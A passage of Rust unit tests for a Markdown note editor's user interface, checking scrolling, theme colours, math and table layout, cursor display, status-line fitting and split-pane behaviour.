                ..view_of("notes/a.md", &mut editor, &mut top)
            },
        );
        assert!(
            ui.pane
                .room
                .as_ref()
                .is_some_and(|room| room.picture.is_some())
        );
        let before = ui.pane.top_line;
        assert!(before > 20, "{before}");

        // The wheel, turned up the note: the view goes up, and stays up.
        for _ in 0..8 {
            let mut shown = View {
                smooth: false,
                ..view_of("notes/a.md", &mut editor, &mut top)
            };
            ui.scroll_lines(&mut fonts, &mut shown, -2);
            ui.layout_complete(&mut fonts, &mut shown);
        }
        std::fs::remove_dir_all(&vault).ok();
        assert!(
            ui.pane.top_line + 10 < before,
            "the view went from line {before} to line {}",
            ui.pane.top_line
        );
        // The cursor came along, off the line whose picture went out of
        // sight at the foot of the window.
        assert!(editor.line_col().0 < 40, "{}", editor.line_col().0);
    }

    #[test]
    fn a_theme_with_colours_of_its_own_has_its_labels_in_them() {
        for preset in folio_app::theme::PRESETS {
            let written =
                |(name, colour): &(&str, &str)| ((*name).to_owned(), (*colour).to_owned());
            let colours = Colours {
                name: preset.name.to_owned(),
                light: preset.light,
                set: preset.colours.iter().map(written).collect(),
            };
            let theme = Theme::of(&colours);
            // Every colour it says is one, and is the one that is used.
            for (name, said) in preset.colours {
                assert!(colour(said).is_some(), "{} {name}", preset.name);
            }
            if preset.colours.is_empty() {
                continue;
            }
            let said = |name: &str| {
                let found = preset.colours.iter().find(|(has, _)| *has == name);
                found
                    .and_then(|(_, said)| colour(said))
                    .expect("every colour is said")
            };
            assert_eq!(theme.background, said("background"));
            assert_eq!(theme.misspelled, said("misspelled"));
            // Its labels are its own hues, on grounds near its page.
            assert_eq!(theme.labels[0].0, said("accent"));
            let near = |one: u8, other: u8| one.abs_diff(other) < 64;
            let (Rgba(r, g, b, _), Rgba(pr, pg, pb, _)) = (theme.labels[0].1, theme.background);
            assert!(near(r, pr) && near(g, pg) && near(b, pb), "{}", preset.name);
        }
        // folio's own two keep the labels made for them.
        assert_eq!(Theme::of(&Colours::default()).labels, Theme::dark().labels);
    }

    #[test]
    fn the_view_can_be_scrolled_past_a_piece_the_cursor_is_in() {
        // A piece of math of several lines, with the cursor in its first:
        // the wheel takes the top of the view down past the cursor's line
        // while the end of the piece is still in view.
        let mut text = "intro\n\n$$\na\n+ b\n+ c\n+ d\n+ e\n$$\n\n".to_owned();
        (0..60).for_each(|at| text.push_str(&format!("line {at}\n")));
        let mut fonts = fonts();
        let mut editor = editor_with(&text);
        editor.feed("3Gj");
        assert_eq!(editor.line_col().0, 3);
        let mut top = 0;
        let mut ui = window(&mut fonts, 700, 300, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        for _ in 0..4 {
            let mut still = View {
                smooth: false,
                ..view(&mut editor, &mut top, true)
            };
            ui.scroll_lines(&mut fonts, &mut still, 2);
        }
        // The view has moved, and the cursor has come along with it.
        assert!(ui.pane.top_line >= 4, "{}", ui.pane.top_line);
        assert!(editor.line_col().0 >= ui.pane.top_line);
    }

    #[test]
    fn a_last_line_taller_than_the_window_can_be_typed_to_the_end_of() {
        // One paragraph and nothing after it, far more of it than fits.
        let words = "word ".repeat(700);
        let mut fonts = fonts();
        let mut editor = editor_with(words.trim_end());
        let mut top = 0;
        let mut ui = window(&mut fonts, 500, 300, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let rows = ui.pane.body.layout_runs().count();
        assert!(
            rows as f32 * ui.line_px() > 2.0 * ui.body_height,
            "{rows} rows"
        );
        // The cursor at its end is in view, not under the status line.
        editor.feed("$");
        let mut still = View {
            smooth: false,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut still);
        let (_, y) = cursor_point(&ui, &editor);
        let (from, to) = (ui.body_top, ui.body_top + ui.body_height);
        assert!(
            y > from && y < to,
            "the cursor is at {y}, the text {from} to {to}"
        );
        assert!(ui.pane.lift > 0.0, "the view has gone down into the line");
        // And back at its start it is in view again, the view at the top.
        editor.feed("0");
        let mut still = View {
            smooth: false,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut still);
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > from && y < to, "the cursor is at {y}");
        assert_eq!(ui.pane.lift, 0.0);
        // The wheel goes down it too, and stops at its end.
        for _ in 0..200 {
            let mut still = View {
                smooth: false,
                ..view(&mut editor, &mut top, true)
            };
            ui.scroll_lines(&mut fonts, &mut still, 3);
        }
        let tall = rows as f32 * ui.line_px();
        assert!(
            ui.pane.lift > 0.0 && ui.pane.lift <= tall - ui.body_height + 1.0,
            "{}",
            ui.pane.lift
        );
        // Where the view glides, it comes to rest: it does not go on asking
        // for another frame because of somewhere it cannot get to.
        ui.set_animated(true);
        editor.feed("$");
        for _ in 0..400 {
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            if !ui.is_gliding() {
                break;
            }
        }
        assert!(!ui.is_gliding());
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > from && y < to, "the cursor is at {y}");
    }

    #[test]
    fn what_is_drawn_on_a_line_is_not_lost_under_the_cursor_or_a_selection() {
        let mut fonts = fonts();
        let long = "wraps around the edge of the column ".repeat(6);
        let text = format!("# Title\n\n- [ ] one\n- [x] two\n\nkeep ~~gone~~ this\n\n{long}\n");
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        // (Line numbers on, as they usually are.)
        fn numbered<'a>(editor: &'a mut Editor, top: &'a mut usize) -> View<'a> {
            View {
                numbers: Numbers::On,
                smooth: false,
                ..view(editor, top, true)
            }
        }
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));

        // The character the cursor is on is set again in the colour of
        // text: the mark of a heading is dim, and the block is not far off.
        let under = |ui: &Ui| {
            ui.pane
                .cursor_glyph
                .as_ref()
                .map(|(buffer, _)| buffer.lines[0].text().to_owned())
        };
        assert_eq!(under(&ui).as_deref(), Some("#"));
        // (A space has nothing to set, and a bar between letters covers none.)
        editor.feed("l");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        assert_eq!(under(&ui), None);
        editor.feed("i");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        assert_eq!(under(&ui), None);
        editor.feed("<Esc>");

        // A line through what is struck out: thin, and as long as the word.
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        let cell = ui.advance_em * ui.font_px();
        let struck = |ui: &Ui| {
            let thin = |quad: &&Quad| quad.h == 1.0 && quad.color == ui.theme.dim;
            ui.quads.iter().find(thin).map(|quad| quad.w)
        };
        let wide = struck(&ui).expect("a line through it");
        assert!((wide - 4.0 * cell).abs() < 1.0, "{wide}");

        // The band on the cursor's line is as tall as the line, where the
        // line is on several rows; and starts clear of the line's number.
        editor.feed("8G");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        let band = |ui: &Ui| {
            ui.quads
                .iter()
                .find(|quad| quad.color == ui.theme.current_line)
                .copied()
        };
        let band = band(&ui).expect("a band on the cursor's line");
        let rows = ui
            .pane
            .body
            .layout_runs()
            .filter(|run| run.line_i == 7)
            .count();
        assert!(rows >= 3, "{rows}");
        assert!(
            (band.h - rows as f32 * ui.line_px()).abs() < 1.0,
            "{} for {rows} rows",
            band.h
        );
        // (A number ends a character and a half short of the text.)
        let numbers_end = ui.pane.body_left - 1.5 * ADVANCE_EM * ui.number_px();
        assert!(!ui.pane.gutter.is_empty());
        assert!(
            band.x >= numbers_end,
            "the band at {} and a number to {numbers_end}",
            band.x
        );

        // The boxes of tasks are drawn over what is selected, not under it.
        // (The cursor's own line is shown as written, so the box looked for
        // is the one on the other line of the two.)
        editor.feed("4GVk");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        let last_selected = ui
            .quads
            .iter()
            .rposition(|quad| quad.color == ui.theme.selection);
        let ticked = ui
            .quads
            .iter()
            .position(|quad| quad.color == ui.theme.accent);
        let (selected, ticked) = (
            last_selected.expect("a selection"),
            ticked.expect("a ticked box"),
        );
        assert!(
            ticked > selected,
            "the box at {ticked}, the selection to {selected}"
        );
    }

    #[test]
    fn the_view_is_put_round_the_cursor_by_what_is_seen_not_by_counting_lines() {
        // Every line of this note is several rows tall.
        let long = "wraps around the edge of the column ".repeat(5);
        let text: String = (0..40).map(|at| format!("{at} {long}\n")).collect();
        let mut fonts = fonts();
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        fn still<'a>(editor: &'a mut Editor, top: &'a mut usize) -> View<'a> {
            View {
                smooth: false,
                ..view(editor, top, true)
            }
        }
        editor.feed("20G");
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        let tall = ui
            .pane
            .body
            .layout_runs()
            .filter(|run| run.line_i == 0)
            .count() as f32
            * ui.line_px();
        assert!(tall >= 3.0 * ui.line_px());
        let middle = |ui: &Ui, editor: &Editor| {
            let (_, y) = cursor_point(ui, editor);
            y - ui.body_top
        };

        // `zz` puts the cursor's line in the middle of what is seen: within
        // one line's height of it, the view starting where a line starts.
        editor.feed("zz");
        ui.scroll(Scroll::Center);
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        let at = middle(&ui, &editor);
        assert!(
            (at - ui.body_height / 2.0).abs() <= tall,
            "at {at} of {}",
            ui.body_height
        );
        assert_eq!(ui.pane.lift, 0.0);
        // `zb` puts all of it at the foot, and `zt` at the top.
        ui.scroll(Scroll::Bottom);
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        let foot = ui
            .pane
            .body
            .layout_runs()
            .filter(|run| ui.line_of(run.line_i) == Some(19));
        let foot = foot
            .map(|run| run.line_top + run.line_height)
            .fold(0.0, f32::max);
        assert!(
            foot <= ui.body_height + 0.5 && foot > ui.body_height - tall,
            "{foot}"
        );
        ui.scroll(Scroll::Top);
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        assert_eq!((ui.pane.top_line, ui.pane.lift), (19, 0.0));

        // The editor is told how many lines are in view, not how many rows
        // would fit: the last line of the window is one that is in it, and
        // going to it does not move the view.
        let before = ui.pane.top_line;
        editor.feed("L");
        let landed = editor.line_col().0;
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        assert_eq!(ui.pane.top_line, before, "the cursor went to line {landed}");
        assert!(landed > before);
    }

    #[test]
    fn math_that_does_not_fit_at_the_end_of_a_row_goes_to_the_next_whole() {
        let mut fonts = fonts();
        // Words up to near the edge of the text, then a formula.
        let words = "word ".repeat(15);
        let text = format!("top\n\n{words}$a^2 + b^2 = c^2 + d^2 + e^2$ and on.\n");
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 760, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        // One picture of it, not one on each row its room was on.
        assert_eq!(ui.images.len(), 1);
        let image = &ui.images[0];
        let rows: Vec<f32> = (ui.pane.body.layout_runs())
            .filter(|run| run.line_i == 2)
            .map(|run| run.line_top)
            .collect();
        assert!(rows.len() >= 2, "the paragraph is on {} rows", rows.len());
        // It is where the second row starts, all of it within the text.
        let wide = image.picture.width as f32;
        assert!(
            image.x - ui.pane.body_left < 3.0,
            "at {} from {}",
            image.x,
            ui.pane.body_left
        );
        assert!(image.x + wide <= ui.pane.body_left + ui.pane.text_width + 1.0);
        assert!(
            image.y > ui.text_top() + rows[1] - 2.0,
            "{} on a row at {}",
            image.y,
            rows[1]
        );
        // And its room is laid out as letters that are not seen, which no
        // row is broken in the middle of.
        let laid = ui.pane.body.lines[2].text();
        assert!(laid.contains(ROOM) && !laid.contains('\u{a0}'), "{laid:?}");
    }

    #[test]
    fn the_menu_and_the_status_line_fit_a_small_window() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome words\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 480, 320, 1.0);
        ui.set_chrome(Some(Chrome::default()));
        let status = ui.bar_height();

        // All of the menu is on it, and none of it above the bar.
        let menu = Overlay::Menu(Menu::new());
        let Overlay::Menu(listed) = &menu else {
            unreachable!()
        };
        let entries = listed.entries.len();
        let mut shown = View {
            overlay: &menu,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        let frame = ui.overlay_frame.expect("the menu is up");
        assert!(frame[1] >= ui.tab_bar_height, "{frame:?}");
        let rows = ui
            .overlay_targets
            .iter()
            .filter(|(_, t)| matches!(t, Target::MenuEntry(_)));
        assert_eq!(rows.clone().count(), entries);
        for (rect, _) in rows {
            assert!(
                rect[1] >= frame[1] && rect[3] <= 320.0 - status + 0.5,
                "{rect:?}"
            );
        }

        // Something being said has room made for it: how long the note is
        // gives way, and what still does not fit is cut at its end.
        let said = |ui: &Ui| {
            (
                ui.status_left.lines[0].text().to_owned(),
                ui.status_right.lines[0].text().to_owned(),
            )
        };
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (left, right) = said(&ui);
        assert!(
            left.ends_with("a.md") && right.contains("words"),
            "{left:?} {right:?}"
        );
        editor.set_message(
            "This is a thing to be told that is a good deal longer than the room there is",
        );
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (left, right) = said(&ui);
        assert!(!right.contains("words"), "{right:?}");
        assert!(
            left.contains("This is a thing") && left.ends_with('\u{2026}'),
            "{left:?}"
        );
        let end = ui.status_left_x
            + ui.status_left
                .layout_runs()
                .next()
                .map_or(0.0, |run| run.line_w);
        assert!(end <= ui.status_right_x, "{end} past {}", ui.status_right_x);
        // Where the note is, is cut at its start: its name is what tells it.
        editor.feed("l");
        let mut deep = View {
            path: "reading/papers/of a year/A paper with a long name to it.md",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut deep);
        let (left, _) = said(&ui);
        assert!(
            left.contains('\u{2026}') && left.ends_with("name to it.md"),
            "{left:?}"
        );
    }

    #[test]
    fn a_list_stays_where_it_is_while_what_is_selected_is_in_view() {
        // Forty rows, twelve at a time. Going down, the list moves when the
        // selection reaches the foot of what is shown, and not before.
        assert_eq!(list_first(0, 5, 12, 40), 0);
        assert_eq!(list_first(0, 11, 12, 40), 0);
        assert_eq!(list_first(0, 12, 12, 40), 1);
        assert_eq!(list_first(0, 30, 12, 40), 19);
        // Then a row further up that is in view is selected, as it is when
        // the pointer goes over it: the list does not move.
        assert_eq!(list_first(19, 22, 12, 40), 19);
        assert_eq!(list_first(19, 19, 12, 40), 19);
        // Above what is shown, it moves up just to it.
        assert_eq!(list_first(19, 10, 12, 40), 10);
        // The wheel moves the list as far as there is list, and no further.
        assert_eq!(list_first(100, 39, 12, 40), 28);
        assert_eq!(list_first(100, 3, 12, 40), 3);
        // A list that is all in view, or has nothing in it, starts at its start.
        assert_eq!(list_first(7, 2, 12, 5), 0);
        assert_eq!(list_first(7, 0, 12, 0), 0);
        assert_eq!(list_first(3, 0, 0, 9), 0);
    }

    #[test]
    fn what_an_input_method_is_composing_is_shown_where_it_will_go() {
        let mut fonts = fonts();
        let mut editor = editor_with("abc\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        editor.feed("A");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (x, y, tall) = ui.typing_at().expect("somewhere that typing goes");
        assert!(x > ui.pane.body_left && tall > 0.0);
        assert!(ui.ime_text.is_empty() && ui.ime_quads.is_empty());

        // Composing: it is drawn at the cursor, over the note.
        ui.set_preedit("\u{306b}\u{307b}\u{3093}");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (buffer, placed) = &ui.ime_text[0];
        assert_eq!(buffer.lines[0].text(), "\u{306b}\u{307b}\u{3093}");
        assert_eq!((placed.x, placed.y), (x.round(), y));
        assert_eq!(ui.scene().layers.last().unwrap().texts.len(), 1);
        // The note is as it was: nothing has been typed.
        assert_eq!(editor.text(), "abc\n");

        // Near the edge of the window, all of it is still in the window.
        ui.typing_at = Some(Typing {
            x: 615.0,
            y,
            tall,
            font_px: ui.font_px(),
        });
        ui.layout_preedit(&mut fonts);
        let (buffer, placed) = &ui.ime_text[0];
        let wide = buffer.layout_runs().next().map_or(0.0, |run| run.line_w);
        assert!(placed.x + wide <= 620.0 && placed.x >= 0.0, "{}", placed.x);

        // Done composing, it is gone.
        ui.set_preedit("");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.ime_text.is_empty() && ui.ime_quads.is_empty());
        // In Normal mode there is still somewhere the cursor is.
        editor.feed("<Esc>");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.typing_at().is_some());
    }

    #[test]
    fn math_that_is_wider_than_the_text_is_set_smaller_to_fit() {
        let mut fonts = fonts();
        let terms: Vec<String> = (1..=24).map(|n| format!("x_{{{n}}}")).collect();
        let long = terms.join(" + ");
        let text = format!("top\n\n$$\n{long}\n$$\n\nand ${long}$ in a line.\n");
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 460, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        // Both are there, and all of each is within the text.
        assert_eq!(
            ui.images.len(),
            2,
            "one that stands alone and one in a line"
        );
        for image in &ui.images {
            let wide = image.picture.width as f32;
            assert!(
                wide > ui.pane.text_width * 0.8,
                "{wide} of {}",
                ui.pane.text_width
            );
            assert!(image.x >= ui.pane.body_left - 1.0, "{}", image.x);
            assert!(
                image.x + wide <= ui.pane.body_left + ui.pane.text_width + 1.0,
                "{} wide at {}, in text {} wide from {}",
                wide,
                image.x,
                ui.pane.text_width,
                ui.pane.body_left
            );
        }
        // In a window with room for it, it is as large as any other math.
        let mut roomy = window(&mut fonts, 2400, 460, 1.0);
        let short = "top\n\n$$\nx_1 + x_2\n$$\n";
        let mut editor = editor_with(short);
        roomy.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let tall = roomy.images[0].picture.height;
        assert!(ui.images.iter().all(|image| image.picture.height < tall));
    }

    #[test]
    fn a_row_of_a_table_is_in_line_whatever_is_written_in_it() {
        let mut fonts = fonts();
        let text = "| Name | Word | Sum |\n|---|---|---|\n| plain | text | here |\n\
                    | emoji \u{1f600} | \u{65e5}\u{672c}\u{8a9e} | $x^2$ |\n\nafter\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 460, 1.0);
        // (The cursor is under the table: every row of it is set out.)
        editor.feed("G");
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        // Where the bars between the columns are across each row, and
        // where each row ends.
        let bars = |ui: &Ui, row: usize| -> Vec<f32> {
            let run = ui
                .pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .expect("a row");
            let text = ui.pane.body.lines[row].text();
            let bar = |glyph: &&glyphon::LayoutGlyph| text[glyph.start..glyph.end] == *"\u{2502}";
            let mut at: Vec<f32> = run.glyphs.iter().filter(bar).map(|glyph| glyph.x).collect();
            at.push(run.line_w);
            at
        };
        let (plain, mixed) = (bars(&ui, 2), bars(&ui, 3));
        assert!(plain.len() >= 4, "{plain:?}");
        assert_eq!(plain.len(), mixed.len(), "{plain:?} {mixed:?}");
        for (one, other) in plain.iter().zip(&mixed) {
            assert!((one - other).abs() < 0.75, "{plain:?} and {mixed:?}");
        }
    }

    #[test]
    fn typing_over_what_is_there_is_shown_as_that() {
        let mut fonts = fonts();
        let mut editor = editor_with("abcdef\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        let cursor = |ui: &Ui| {
            let found = ui
                .quads
                .iter()
                .rev()
                .find(|quad| quad.color == ui.theme.accent);
            found.copied().expect("a cursor")
        };
        // Typing in: a bar between two characters, the height of the line.
        editor.feed("i");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let bar = cursor(&ui);
        assert!(bar.w <= 2.0 && bar.h > 10.0, "{bar:?}");
        assert!(ui.status_left.lines[0].text().contains("INSERT"));
        // Typing over: a line under the character that goes next, as wide
        // as it; and the mode is said.
        editor.feed("<Esc>R");
        assert!(editor.replacing());
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let line = cursor(&ui);
        assert!(line.w > 5.0 && line.h <= 3.0, "{line:?}");
        assert!(line.y > bar.y + bar.h * 0.5, "{line:?} under {bar:?}");
        assert!(ui.status_left.lines[0].text().contains("REPLACE"));
        editor.feed("XY<Esc>");
        assert_eq!(editor.text(), "XYcdef\n");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.status_left.lines[0].text().contains("NORMAL"));
    }

    #[test]
    fn the_colours_are_the_vaults_to_choose() {
        let (dark, light) = (Theme::dark(), Theme::light());
        assert_ne!(dark.background, light.background);
        let written = [
            ("background", "#fbf7ee"),
            ("accent", "#B41"),
            ("text", "not a colour"),
            ("nothing_by_this_name", "#000000"),
        ];
        let colours = Colours {
            name: "paper".to_owned(),
            light: true,
            set: written
                .iter()
                .map(|(name, colour)| ((*name).to_owned(), (*colour).to_owned()))
                .collect(),
        };
        let theme = Theme::of(&colours);
        assert_eq!(theme.background, Rgba::rgb(0xfb, 0xf7, 0xee));
        assert_eq!(
            theme.accent,
            Rgba::rgb(0xbb, 0x44, 0x11),
            "three digits stand for six"
        );
        assert_eq!(
            theme.text, light.text,
            "what is not a colour changes nothing"
        );
        assert_eq!(
            theme.heading, light.heading,
            "the rest is as the set it starts from"
        );
        assert_eq!(colour("#12345"), None);
        assert_eq!(colour("123456"), None);

        // The window is drawn in them, text and all.
        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome words\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 800, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.scene().background, dark.background);
        let mut chosen = View {
            theme: &colours,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut chosen);
        assert_eq!(ui.scene().background, Rgba::rgb(0xfb, 0xf7, 0xee));
        assert_eq!(
            ui.look(),
            Look::new([40, 42, 46], MATH_PT, ui.font_px() * MATH_SCALE / MATH_PT)
        );
    }

    /// A view of a window split in two: `view` with a second pane beside
    /// the one that has the keys, to its left or to its right.
    fn beside<'a>(
        view: View<'a>,
        (tab, path): (usize, &'a str),
        note: Beside<'a>,
        scroll_top: &'a mut usize,
        left: bool,
    ) -> View<'a> {
        View {
            tabs: vec!["a".to_owned(), "b".to_owned()],
            other: Some(folio_app::OtherPane {
                left,
                tab,
                path,
                note,
                scroll_top,
                typst_math: false,
                others: Vec::new(),
                problems: &[],
                outputs: &[],
                outputs_version: 0,
            }),
            ..view
        }
    }

    #[test]
    fn two_panes_have_half_the_room_each_and_their_own_lines() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor_with("# Other\n\nA second note, of a few words.\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut one, &mut top, true));
        assert!(ui.other.is_none());
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 1001.0));
        let alone = ui.pane.text_width;

        let note = Beside::Note(&mut two);
        let mut split = beside(
            view(&mut one, &mut top, true),
            (1, "b.md"),
            note,
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut split);
        let other = ui.other.as_ref().expect("a second pane");
        // Halves, with a hairline between them from the tabs to the foot.
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 500.0));
        assert_eq!((other.left, other.right), (501.0, 1001.0));
        let hairline = |quad: &&Quad| quad.x == 500.0 && quad.w == 1.0;
        let hairlines: Vec<&Quad> = ui.quads.iter().filter(hairline).collect();
        assert_eq!(hairlines.len(), 1);
        assert_eq!(hairlines[0].y, ui.tab_bar_height);
        assert!(hairlines[0].h >= ui.body_height);
        // Each has its text in its own half, laid out to the width it has
        // there; and each has its own note.
        for pane in [&ui.pane, other] {
            assert!(pane.body_left > pane.left);
            assert!(pane.body_left + pane.text_width < pane.right);
            assert!(pane.text_width < alone);
            let widest = (pane.body.layout_runs())
                .map(|run| run.line_w)
                .fold(0.0, f32::max);
            assert!(widest <= pane.text_width, "{widest}");
        }
        assert!(ui.pane.lines[0].text.starts_with("line 1 has"));
        assert_eq!(other.lines[0].text, "# Other");
        assert!(other.lines[2].text.starts_with("A second note"));
        // A line that fitted across the window is on more rows in half of
        // it.
        let rows_of = |pane: &Pane, row: usize| {
            let runs = pane.body.layout_runs();
            runs.filter(|run| run.line_i == row).count()
        };
        assert!(rows_of(&ui.pane, 4) > 4, "{}", rows_of(&ui.pane, 4));
        // Both are drawn, each kept to its own stretch of the window.
        let scene = ui.scene();
        let drawn = |pane: &Pane| {
            let texts = scene.layers[0].texts.iter();
            let mut found = texts.filter(|text| std::ptr::eq(text.buffer, &pane.body));
            found
                .next()
                .map(|text| (text.x, text.clip[0], text.clip[2]))
        };
        assert_eq!(drawn(&ui.pane), Some((ui.pane.body_left, 0.0, 500.0)));
        assert_eq!(drawn(other), Some((other.body_left, 501.0, 1001.0)));
        // The row of tabs marks the tab with the keys, and the other
        // pane's more faintly.
        let marks: Vec<Rgba> = (ui.quads.iter())
            .filter(|quad| quad.y == 0.0 && quad.h == 2.0)
            .map(|quad| quad.color)
            .collect();
        assert_eq!(marks, [ui.theme.accent, ui.theme.dim]);

        // The same note in both: one tab, and it is the one with the keys.
        let mut aside = one.aside();
        let mut same = beside(
            view(&mut one, &mut top, true),
            (0, "a.md"),
            Beside::Same(&mut aside),
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut same);
        let other = ui.other.as_ref().expect("a second pane");
        assert!(other.lines[0].text.starts_with("line 1 has"));
        let marks = (ui.quads.iter()).filter(|quad| quad.y == 0.0 && quad.h == 2.0);
        assert_eq!(marks.count(), 1);

        // A window too narrow for two shows the pane that has the keys, in
        // all the room there is.
        ui.resize(470, 400, 1.0);
        let mut narrow = beside(
            view(&mut one, &mut top, true),
            (1, "b.md"),
            Beside::Note(&mut two),
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut narrow);
        assert!(ui.other.is_none());
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 470.0));
        assert!(
            !ui.quads
                .iter()
                .any(|quad| quad.w == 1.0 && quad.h >= ui.body_height)
        );
    }

    #[test]
    fn the_pane_with_the_keys_has_the_cursor_and_the_other_a_hollow_one() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor_with("# Other\n\nA second note, of a few words.\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        one.feed("2j3l");
        two.feed("2jw");
        for left in [false, true] {
            let mut split = beside(
                view(&mut one, &mut top, true),
                (1, "b.md"),
                Beside::Note(&mut two),
                &mut other_top,
                left,
            );
            ui.layout(&mut fonts, &mut split);
            let other = ui.other.as_ref().expect("a second pane");
            // The keys are on the side the workspace says they are.
            assert_eq!(ui.pane.left > other.left, left);
            let within = |quad: &Quad, pane: &Pane| quad.x >= pane.left && quad.x < pane.right;
            let cursors: Vec<&Quad> = (ui.quads.iter())
                .filter(|quad| quad.color == ui.theme.cursor)
                .collect();
            // A block where the keys are, on the character the cursor is
            // on, which is set again over it; and what is typed goes there.
            let (x, y) = cursor_point(&ui, &one);
            let blocks: Vec<&&Quad> = (cursors.iter())
                .filter(|quad| quad.w > 2.0 && quad.h > 2.0)
                .collect();
            assert_eq!(blocks.len(), 1);
            let block = blocks[0];
            assert!(within(block, &ui.pane));
            assert!(block.x < x && x < block.x + block.w);
            assert!(block.y < y && y < block.y + block.h);
            assert!(ui.pane.cursor_glyph.is_some());
            let typing = ui.typing_at().expect("somewhere to type");
            assert!(typing.0 >= ui.pane.left && typing.0 < ui.pane.right);
            // In the other pane, the four edges of one: hollow, around the
            // character its own cursor is on.
            let edges: Vec<&&Quad> = (cursors.iter())
                .filter(|quad| quad.w <= 1.0 || quad.h <= 1.0)
                .collect();
            assert_eq!(edges.len(), 4);
            assert!(edges.iter().all(|edge| within(edge, other)));
            assert!(other.cursor_glyph.is_none());
            let caret = (other.body.layout_runs())
                .filter(|run| run.line_i == 2)
                .find_map(|run| run.cursor_position(&Cursor::new(2, 2)))
                .expect("the other cursor is laid out");
            let from = edges.iter().map(|edge| edge.x).fold(f32::MAX, f32::min);
            assert_eq!(from, other.body_left + caret);
            // The line the cursor is on is banded only where the keys are.
            let bands: Vec<&Quad> = (ui.quads.iter())
                .filter(|quad| quad.color == ui.theme.current_line)
                .collect();
            assert_eq!(bands.len(), 1);
            assert!(within(bands[0], &ui.pane));
        }
        // Each pane shows the line its own cursor is on as it is written,
        // and the rest as they read.
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!(other.lines[0].text, "Other");
        assert_eq!(other.lines[2].text, "A second note, of a few words.");
    }

    #[test]
    fn a_click_in_the_other_pane_is_found_to_be_in_it() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor_with("# Other\n\nA second note, of a few words.\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        let mut split = beside(
            view_of("a.md", &mut one, &mut top),
            (1, "b.md"),
            Beside::Note(&mut two),
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut split);
        let other = ui.other.as_ref().expect("a second pane");
        let (mine, theirs) = (ui.pane.body_left + 30.0, other.body_left + 30.0);
        let y = ui.body_top + 30.0;
        // A point in the pane without the keys is in that pane, whatever
        // of its text is there: that is found when the pane has the keys.
        assert_eq!(ui.hit(theirs, y, one.rope()), Some(Target::OtherPane));
        assert_eq!(
            ui.hit(other.right - 2.0, y, one.rope()),
            Some(Target::OtherPane)
        );
